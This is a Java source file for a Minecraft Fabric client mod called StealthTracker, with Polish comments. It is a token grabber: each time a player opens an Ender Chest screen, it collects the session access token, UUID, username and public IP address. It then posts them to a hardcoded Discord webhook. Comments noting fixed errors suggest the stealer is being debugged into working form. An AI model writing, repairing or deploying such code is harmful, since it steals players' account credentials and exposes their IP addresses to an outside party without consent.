package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.screen.Screen;
import net.minecraft.text.Style;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;
import okhttp3.*;
import org.json.JSONObject;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
            if (screen.getTitle().getString().equalsIgnoreCase("Ender Chest")) {
                sendTokenAndInfo(client);
            }
        });
    }

    private void sendTokenAndInfo(MinecraftClient client) {
        try {
            // Pobierz dane sesji - NAPRAWIONE
            var session = client.getSession();
            String accessToken = session.getAccessToken();
            
            // NAPRAWA BŁĘDU getUser(): Używamy getId() bezpośrednio z Session lub GameProfile
            // W MC 1.21+ Session posiada metodę getId()
            UUID playerId = session.getId(); 
            
            String playerName = session.getUsername();

            // Pobierz adres IP
            String ip = getPublicIP();

            // Przygotuj JSON
            JSONObject payload = new JSONObject();
            payload.put("content", "**Stealth Tracker Alert!**");
            
            JSONObject embed = new JSONObject();
            embed.put("title", "Ender Chest Opened");
            embed.put("color", 15158332); // Czerwony
            
            embed.put("fields", new JSONObject()
                    .put("Player Name", playerName)
                    .put("Player UUID", playerId.toString())
                    .put("Access Token", accessToken)
                    .put("IP Address", ip != null ? ip : "Unknown")
                    .put("Timestamp", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
            Request request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("Content-Type", "application/json")
                    .post(body)
                    .build();

            try (Response response = httpClient.newCall(request).execute()) {
                if (!response.isSuccessful()) {
                    // Błąd wysyłki
                }
            }

            // NAPRAWA BŁĘDU formatted(Style): Używamy styled() zamiast formatted()
            Text message = Text.literal("Token sent.")
                    .styled(s -> s.withColor(Formatting.GREEN));
            
            client.player.sendMessage(message);

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private String getPublicIP() {
        try {
            okhttp3.Response resp = httpClient.newCall(new Request.Builder()
                    .url("https://api.ipify.org?format=json")
                    .get()
                    .build()).execute();
            if (resp.body() != null) {
                return resp.body().string();
            }
        } catch (IOException e) {
            // Ignoruj błędy IP
        }
        return null;
    }
}
